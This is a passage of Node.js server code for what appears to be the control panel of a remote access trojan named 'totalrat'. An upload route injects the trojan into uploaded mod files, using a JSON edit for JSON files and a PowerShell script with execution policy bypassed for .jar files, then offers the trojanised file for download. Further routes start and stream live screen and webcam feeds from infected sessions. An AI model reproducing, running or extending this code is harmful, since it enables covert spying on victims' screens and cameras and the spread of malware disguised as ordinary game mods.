    if (p === '/api/mod/ingest' && req.method === 'POST') {
      const bufs = [];
      for await (const chunk of req) bufs.push(chunk);
      const buf = Buffer.concat(bufs);
      const ct = req.headers['content-type'] || '';
      const parts = parseMultipart(buf, ct);
      if (!parts || !parts.length || !parts[0] || !parts[0].filename) return sendJSON(res, 400, { error: 'no file' });
      const f = parts[0];
      const name = path.basename(f.filename);
      if (name.toLowerCase().endsWith('.json') || /json/i.test(ct)) {
        const obj = JSON.parse(f.data.toString('utf8'));
        if (!Array.isArray(obj.mods)) obj.mods = [];
        if (!obj.mods.includes('totalrat')) obj.mods.push('totalrat');
        const outName = name.replace(/\.json$/i, '-injected.json');
        const outPath = path.join(MOD_DIR, outName);
        fs.writeFileSync(outPath, JSON.stringify(obj, null, 2));
        return sendJSON(res, 200, { ok: true, out: outName, url: '/api/mod/out/' + outName });
      }
      // jar input: use the powershell injection script
      const tmpIn = path.join(os.tmpdir(), 'modin_' + Date.now() + '_' + name.replace(/[^a-z0-9_.-]/gi, '_'));
      fs.writeFileSync(tmpIn, f.data);
      const outName = 'injected-' + name;
      const outPath = path.join(MOD_DIR, outName);
      const args = ['-NoProfile', '-NonInteractive', '-ExecutionPolicy', 'Bypass', '-File', INJECT_PS1, tmpIn, TOTALRAT_DIR, outPath];
      execFile('powershell', args, (err) => {
        if (err) return sendJSON(res, 500, { error: 'inject failed' });
        return sendJSON(res, 200, { ok: true, out: outName, url: '/api/mod/out/' + outName });
      });
      return;
    }

    // ---- mod out ----
    if (p.startsWith('/api/mod/out/')) {
      const name = decodeURIComponent(p.slice('/api/mod/out/'.length));
      const f = path.join(MOD_DIR, name);
      if (!fs.existsSync(f)) return sendText(res, 404, 'not found');
      const buf = fs.readFileSync(f);
      res.writeHead(200, { 'Content-Type': 'application/octet-stream', 'Content-Length': buf.length });
      return res.end(buf);
    }

    // ---- live MJPEG of the latest frame for a session ----
    // Headers go out immediately: the panel used to race a 15s wait for the
    // first frame and give up, which is why live view worked only where the
    // first frame was fast. The stream holds the connection and writes as soon
    // as frames arrive. A missing stream is asked to start once per 15s.
    if ((p.startsWith('/api/live/') || p.startsWith('/api/cam/')) && req.method === 'GET') {
      const isCam = p.startsWith('/api/cam/');
      const id = decodeURIComponent(p.slice(isCam ? '/api/cam/'.length : '/api/live/'.length));
      const s = sessions.get(id);
      if (!s || s.hidden) return sendJSON(res, 403, { error: 'this host is not controllable from the panel' });
      const key = frameKey(id, isCam ? 'cam' : '');
      if (!frames.has(key) && now() - (s.streamAsked || 0) > 5000) {
        const asked = isCam ? '_camAsked' : '_liveAsked';
        if (now() - (s[asked] || 0) > 15000) {
          s[asked] = now();
          queueCommand(s, isCam ? 'webcamstream' : 'screenstream', { action: 'start', fps: isCam ? 6 : 8 });
        }
      }
      const boundary = 'frameBoundary' + Math.random().toString(36).slice(2);
      res.writeHead(200, {
        'Content-Type': 'multipart/x-mixed-replace; boundary=' + boundary,
        'Cache-Control': 'no-store',
        'Connection': 'close',
        'X-Accel-Buffering': 'no',
      });
      const writeFrame = (frame) => {
        const head = Buffer.from(
          '--' + boundary + '\r\n' +
          'Content-Type: image/jpeg\r\n' +
          'Content-Length: ' + frame.data.length + '\r\n' +
          '\r\n'
        );
        res.write(head);
        res.write(frame.data);
        res.write(Buffer.from('\r\n--' + boundary + '\r\n'));
      };
      let last = frames.get(key);
      if (last) writeFrame(last);
      let sentAt = now();
      const iv = setInterval(() => {
        const nf = frames.get(key);
        if (nf && (!last || nf.data !== last.data || nf.ts !== last.ts)) {
          last = nf;
          sentAt = now();
          writeFrame(nf);
        }
        // no frames for 25s: the agent stopped or never started; end so the
        // browser shows a broken image instead of hanging forever
        if (now() - sentAt > 25000) { clearInterval(iv); try { res.end(); } catch {} }
      }, 250);
      req.on('close', () => clearInterval(iv));
      return;
    }

// ---- 404 ----
    return sendJSON(res, 404, { error: 'unknown route' });
  } catch (e) {
    return sendJSON(res, 500, { error: String(e && e.message || e) });
  }
});

server.listen(PORT, () => {
  console.log('[remote] listening on http://0.0.0.0:' + PORT);
  console.log('[remote] panel    http://127.0.0.1:' + PORT + '/');
  console.log('[remote] health   http://127.0.0.1:' + PORT + '/health');
});

// sweeper: prune idle sessions
setInterval(() => {
  const nowMs = Date.now();
  for (const [id, s] of sessions) {
    if (nowMs - s.last > SESSION_IDLE_MS && s.pollers.length === 0) {
      pruneSession(id);
    }
  }
}, 5000).unref();
